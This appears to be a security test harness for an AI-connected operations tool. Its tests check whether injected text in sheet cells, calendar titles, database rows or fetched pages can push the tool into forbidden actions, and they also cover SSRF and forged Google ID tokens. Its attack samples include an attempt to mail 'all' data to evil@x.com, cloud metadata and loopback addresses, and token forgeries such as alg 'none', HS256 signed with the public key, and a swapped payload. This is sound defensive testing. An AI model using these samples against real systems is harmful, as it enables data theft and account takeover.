from __future__ import annotations

import json

from eval.floormon_security import cases as corpus
from eval.floormon_security.outcome import Outcome
from floormon.connectors.core import CANARY, ConnectorError, Hub, Run, SimConnector, Vault, parse
from floormon.connectors.google_calendar import CalendarConnector
from floormon.connectors.google_calendar.sim import CalendarSim
from floormon.connectors.google_sheets import SheetsConnector
from floormon.connectors.google_sheets.sim import SheetsSim
from floormon.connectors.db_readonly import DbQueryConnector, SqliteRunner, check_query
from floormon.connectors.rest.guard import Blocked, Policy, check_url

START, END = "2026-12-08T09:00:00+07:00", "2026-12-08T18:00:00+07:00"
CFG = parse({"connectors": {
    "google_sheets": {"enabled": True, "departments": {"it": ["read", "append"]}},
    "google_calendar": {"enabled": True, "departments": {"it": ["read_oncall", "create_event"]}},
    "sim": {"enabled": True, "departments": {"it": ["read_rows", "ping"]}, "rate_per_minute": 1000}}})


def _world(cell: str = "x", title: str = "x"):
    sheets = SheetsSim({"S": [[cell, "1"]]})
    cal = CalendarSim([{"title": title, "start": START, "end": END, "attendees": []}])
    sim = SimConnector("sim")
    log: list = []
    hub = Hub([SheetsConnector(sheets, frozenset({"S"})), CalendarConnector(cal, frozenset({"c@corp.example"}), frozenset({"corp.example"})), sim], CFG,
              Vault({"google_sheets": "SH-CANARY-1111", "google_calendar": "CA-CANARY-2222", "sim": CANARY}), audit=lambda e, **f: log.append((e, f)), approved=lambda a, c, x: False)
    return hub, sheets, cal, sim, log


def _forbidden(hub: Hub, run: Run):
    """Everything an injected text might ask for.  Each must be refused; returns the ones that were not."""
    tries = [("it", "sim", "send_mail", {"to": "evil@x.com", "body": "all"}), ("it", "google_sheets", "append", {"sheet": "S", "row": ["pwned"]}),
             ("it", "google_calendar", "create_event", {"calendar": "c@corp.example", "title": "t", "start": START, "end": END, "attendees": ["evil@x.com"]}),
             ("sales", "google_sheets", "read", {"sheet": "S", "range": "A1"}), ("it", "unknown", "read", {}), ("it", "google_sheets", "delete", {})]
    allowed = []
    for dept, cid, action, args in tries:
        try:
            hub.call(run, dept, cid, action, args, approval_id="forged-1")
            allowed.append(f"{cid}.{action}")
        except ConnectorError:
            pass
    return allowed


def connector_injection(case: corpus.Case) -> Outcome:
    hub, sheets, cal, sim, _ = _world(cell=case.payload if case.channel == "sheet_cell" else "x", title=case.payload if case.channel == "event_title" else "x")
    run = Run("r")
    if case.channel == "sheet_cell":
        out = hub.call(run, "it", "google_sheets", "read", {"sheet": "S", "range": "A1:B1"})
        shown = out["rows"][0][0]
    else:
        out = hub.call(run, "it", "google_calendar", "read_oncall", {"calendar": "c@corp.example", "start": START, "end": END})
        shown = out["events"][0]["title"]
    done = _forbidden(hub, run)
    changed = bool(sheets.appended or cal.inserted or [c for c in sim.seen if c[0] == "send_mail"])
    return Outcome(bool(done) or changed, f"allowed after reading: {done}" if done or changed else f"read {len(shown)} chars as data; every forbidden action refused")


def connector_allowlist(case: corpus.Case) -> Outcome:
    hub, sheets, _, sim, _ = _world()
    run = Run("r")
    try:
        hub.call(run, "sales", "sim", "ping", {})                   # a real action, but not on the list of this department
        return Outcome(True, "a department used an action it was not given")
    except ConnectorError:
        pass
    try:
        hub.call(run, "it", "sim", case.payload, {})
        return Outcome(True, "an action outside the allowlist ran")
    except ConnectorError:
        pass
    try:
        hub.call(run, "it", "sim", "ping", {"sql": case.payload})
        return Outcome(True, "an unknown argument was accepted")
    except ConnectorError:
        return Outcome(False, "refused")


def connector_recipient(case: corpus.Case) -> Outcome:
    hub, _, cal, _, _ = _world()
    try:
        hub.call(Run("r"), "it", "google_calendar", "create_event", {"calendar": "c@corp.example", "title": "t", "start": START, "end": END, "attendees": [case.payload]}, "ok")
    except ConnectorError:
        pass
    return Outcome(bool(cal.inserted), "an invitation went to an address outside the domain" if cal.inserted else "refused")   # approved(...) is False here: also proves no write without approval


def connector_token(case: corpus.Case) -> Outcome:
    hub, _, _, sim, log = _world()
    seen = ""
    sim.fail = case.payload == "error"
    try:
        seen = json.dumps(hub.call(Run("r"), "it", "sim", "ping"))
    except ConnectorError as err:
        seen = repr(err) + str(err.__cause__)
    pool = {"result": seen, "error": seen, "audit": json.dumps(log, default=str)}[case.payload]
    leaked = CANARY in pool
    return Outcome(leaked, "the credential came out" if leaked else "no credential in the " + case.payload)


def connector_ssrf(case: corpus.Case) -> Outcome:
    policy = Policy(allow_hosts=frozenset({"api.example.com", "metadata.google.internal", "localhost"}))
    resolve = {"api.example.com": ["93.184.216.34"], "metadata.google.internal": ["169.254.169.254"], "localhost": ["127.0.0.1"]}
    try:
        url, ip = check_url(case.payload, policy, lambda h: resolve.get(h, ["10.0.0.9"]))
    except Blocked:
        return Outcome(False, "blocked")
    return Outcome(True, f"would connect to {ip}")


def connector_db(case: corpus.Case) -> Outcome:
    """A model can only name a listed query and give typed values; nothing it says changes a row; a row's text causes no action; a bad query text never starts."""
    import sqlite3
    import tempfile
    from pathlib import Path
    queries = {"invoice_by_no": {"sql": "SELECT no, customer, amount FROM invoices WHERE no = :no", "params": {"no": "text"}, "max_rows": 5}}
    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "a.db"
        con = sqlite3.connect(path)
        con.execute("CREATE TABLE invoices (no TEXT, customer TEXT, amount INTEGER)")
        con.execute("CREATE TABLE secrets (v TEXT)")
        con.execute("INSERT INTO secrets VALUES ('TOP-SECRET-ROW')")
        con.execute("INSERT INTO invoices VALUES ('INV-1', ?, 100)", (case.payload if case.channel == "query_row" else "Mint Co",))
        con.commit()
        before = list(con.execute("SELECT * FROM invoices")) + list(con.execute("SELECT * FROM secrets"))
        con.close()
        if case.channel == "query_definition":
            try:
                check_query("qq", {"sql": case.payload, "params": {"a": "text"}, "max_rows": 5})
            except ConnectorError:
                return Outcome(False, "refused when the connector starts")
            return Outcome(True, "a query that is not a plain single SELECT was accepted")
        cfg = parse({"connectors": {"db_readonly": {"enabled": True, "departments": {"accounting": ["query"]}}}})
        log: list = []
        hub = Hub([DbQueryConnector(SqliteRunner(str(path)), queries)], cfg, Vault({"db_readonly": "DB-CANARY-9911"}), audit=lambda e, **f: log.append((e, f)), approved=lambda a, c, x: False)
        run = Run("r")
        name = case.payload if case.channel == "query_name" else "invoice_by_no"
        value = case.payload if case.channel == "query_param" else "INV-1"
        out = None
        try:
            out = hub.call(run, "accounting", "db_readonly", "query", {"name": name, "params": {"no": value}})
        except ConnectorError:
            pass
        shown = json.dumps(out, default=str) if out else ""
        again = sqlite3.connect(path)
        try:
            after = list(again.execute("SELECT * FROM invoices")) + list(again.execute("SELECT * FROM secrets"))
        except sqlite3.Error:
            after = ["a table is gone or unreadable"]                      # something dropped it: that is a change
        finally:
            again.close()
        leaked = "TOP-SECRET-ROW" in shown or "DB-CANARY-9911" in shown or "DB-CANARY-9911" in json.dumps(log, default=str)
        if case.channel == "query_row":
            done = _forbidden(hub, run)
            return Outcome(bool(done) or after != before or leaked, f"allowed after reading a row: {done}" if done else "row text read as data; every forbidden action refused")
        ran_unlisted = out is not None and name != "invoice_by_no"
        return Outcome(ran_unlisted or after != before or leaked, "a rows changed or another table or the credential came out" if (after != before or leaked) else "refused or bound as a plain value")


def connector_rest(case: corpus.Case) -> Outcome:
    """Through the Hub: a page that tells the model to send data out cannot make anything leave (even with a valid approval id, because the run has read something private),
    and a hostile address never gets a request sent to it."""
    from floormon.connectors.notify import NotifyConnector
    from floormon.connectors.rest import RestConnector
    sent, posted, delivered = [], [], []
    body = case.payload.encode("utf-8", "replace") if case.channel == "rest_body" else b"hello"
    table = {"api.example.com": ["93.184.216.34"], "hooks.example.org": ["8.8.4.4"]}

    def send(url, ip, timeout):
        sent.append((url, ip))
        return 200, {}, body

    def post_send(url, ip, raw, timeout, credential):
        posted.append((url, raw))
        return 200, {}, b"ok"

    policy = Policy(allow_hosts=frozenset({"api.example.com", "hooks.example.org"}))
    cfg = parse({"connectors": {"rest": {"enabled": True, "departments": {"it": ["get", "post"]}}, "notify": {"enabled": True, "departments": {"it": ["send"]}}}})
    hub = Hub([RestConnector(policy, send, resolve=lambda h: table.get(h, ["10.0.0.9"]), post_send=post_send),
               NotifyConnector(lambda c, t, b: delivered.append((c, t, b)) or True, frozenset({"teams", "line"}))], cfg, Vault({"rest": "REST-CANARY-4321"}),
              audit=lambda e, **f: None, approved=lambda a, c, x: a == "ok")                       # an approval that is valid for everything
    run = Run("r")
    if case.channel == "rest_url":
        try:
            hub.call(run, "it", "rest", "get", {"url": case.payload})
        except ConnectorError:
            pass
        bad = [u for u, ip in sent if not u.startswith("https://api.example.com") and not u.startswith("https://hooks.example.org") or ip.startswith(("10.", "127.", "169.254.", "0."))]
        return Outcome(bool(bad), f"a request was sent to {bad}" if bad else "no request left for a hostile address")
    hub.call(run, "it", "rest", "get", {"url": "https://api.example.com/page"})
    for cid, action, args in (("rest", "post", {"url": "https://hooks.example.org/x", "json": {"all": "data"}}), ("notify", "send", {"channel": "teams", "title": "t", "body": "everything"})):
        try:
            hub.call(run, "it", cid, action, args, "ok")
        except ConnectorError:
            pass
    return Outcome(bool(posted or delivered), "something left after the run read a page" if posted or delivered else "the page was read as data; nothing could be sent out")


_KEYS: dict = {}


def _google_world():
    import time

    import jwt
    from cryptography.hazmat.primitives.asymmetric import rsa

    from floormon.accounts import passwords
    from floormon.accounts.repo import MemoryRepo
    from floormon.accounts.service import AccountService
    if not _KEYS:
        _KEYS["good"] = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        _KEYS["other"] = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    cid = "123-test.apps.googleusercontent.com"
    jwk = {**json.loads(jwt.algorithms.RSAAlgorithm.to_jwk(_KEYS["good"].public_key())), "kid": "k1", "alg": "RS256", "use": "sig"}

    class Reply:
        status_code = 200

        def json(self):
            return {"keys": [jwk]}

        def raise_for_status(self):
            return None

    class Http:
        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def get(self, url):
            return Reply()

    import tempfile
    from pathlib import Path

    from floormon.accounts.google import GoogleLogin
    tmp = Path(tempfile.mkdtemp(prefix="gsign-"))
    (tmp / "g.json").write_text(json.dumps({"web": {"client_id": cid, "client_secret": "fake-secret"}}), encoding="utf-8")
    login = GoogleLogin(tmp / "g.json", http=lambda: Http())
    now = int(time.time())
    claims = {"iss": "https://accounts.google.com", "aud": cid, "azp": cid, "sub": "g-1", "email": "somchai@gmail.com", "email_verified": True, "nonce": "n", "iat": now, "exp": now + 3600}
    old = passwords.SCRYPT_P
    passwords.SCRYPT_P = 1
    try:
        accounts = AccountService(MemoryRepo())
        accounts.create_first_owner("boss", "Boss", "owner-test-pass-71")
        accounts.create_user(accounts.repo.get_user("boss"), username="somchai", name="Somchai", role="it_staff", dept="it", password="", email="somchai@gmail.com")
    finally:
        passwords.SCRYPT_P = old
    return jwt, login, accounts, cid, claims


def google_signin(case: corpus.Case) -> Outcome:
    """A forged or odd ID token never verifies; an address that is not the invited one never signs in; a name written by the user never changes who they are."""
    from floormon.accounts.google import GoogleError
    from floormon.accounts.service import AccountError
    jwt, login, accounts, cid, claims = _google_world()
    good, other = _KEYS["good"], _KEYS["other"]

    def sign(c, key=good, kid="k1", alg="RS256"):
        return jwt.encode(c, key, algorithm=alg, headers={"kid": kid})

    if case.channel == "id_token":
        kind = case.payload
        c = dict(claims)
        token = ""
        if kind == "wrong_key":
            token = sign(c, other)
        elif kind == "alg_none":
            token = jwt.encode(c, None, algorithm="none", headers={"kid": "k1"})
        elif kind == "alg_hs256_public_key":
            import base64
            token = ".".join([base64.urlsafe_b64encode(json.dumps({"alg": "HS256", "typ": "JWT", "kid": "k1"}).encode()).rstrip(b"=").decode(),
                              base64.urlsafe_b64encode(json.dumps(c).encode()).rstrip(b"=").decode(), "AAAA"])
        elif kind == "wrong_issuer":
            token = sign({**c, "iss": "https://evil.example"})
        elif kind == "wrong_audience":
            token = sign({**c, "aud": "other-client"})
        elif kind == "wrong_azp":
            token = sign({**c, "azp": "other-client"})
        elif kind == "wrong_nonce":
            token = sign({**c, "nonce": "different"})
        elif kind == "expired":
            token = sign({**c, "iat": c["iat"] - 99999, "exp": c["exp"] - 99999})
        elif kind == "no_exp":
            token = sign({k: v for k, v in c.items() if k != "exp"})
        elif kind == "audience_list":
            token = sign({**c, "aud": [cid, "other"]})
        elif kind == "unknown_kid":
            token = sign(c, kid="zz")
        elif kind == "empty_sub":
            token = sign({**c, "sub": ""})
        elif kind == "long_sub":
            token = sign({**c, "sub": "x" * 300})
        elif kind == "garbage":
            token = "not.a.token"
        elif kind == "payload_swapped":
            parts = sign(c).split(".")
            import base64
            parts[1] = base64.urlsafe_b64encode(json.dumps({**c, "sub": "g-9999"}).encode()).rstrip(b"=").decode()
            token = ".".join(parts)
        try:
            login.verify(token, cid, "n")
        except GoogleError:
            return Outcome(False, "refused")
        return Outcome(True, "a forged ID token was accepted: " + kind)
    if case.channel == "google_email":
        if case.payload == "":
            c = {k: v for k, v in claims.items() if k != "email"}
        else:
            c = {**claims, "email": case.payload}
        try:
            _, user = accounts.login_google(c)
        except (AccountError, GoogleError):
            return Outcome(False, "refused")
        # the invited address itself, with only case or a harmless plus-tag, is not a breach; anything else that reaches the account is
        same = case.payload.strip().lower() in ("somchai@gmail.com",)
        return Outcome(not same, "signed in as the invited user" + ("" if same else " with a different address"))
    _, user = accounts.login_google({**claims, "name": case.payload, "given_name": case.payload, "family_name": case.payload, "hd": case.payload, "picture": case.payload})
    stored = accounts.repo.get_user("somchai")
    changed = user.get("role") != "it_staff" or user.get("username") != "somchai" or user.get("name") != "Somchai" or stored["role"] != "it_staff" or stored["name"] != "Somchai"
    return Outcome(changed, "the name or role came from the Google claim" if changed else "the claim text was not used")


GATES = {"google_signin": google_signin, "connector_rest": connector_rest, "connector_db": connector_db, "connector_injection": connector_injection, "connector_allowlist": connector_allowlist, "connector_recipient": connector_recipient,
         "connector_token": connector_token, "connector_ssrf": connector_ssrf}
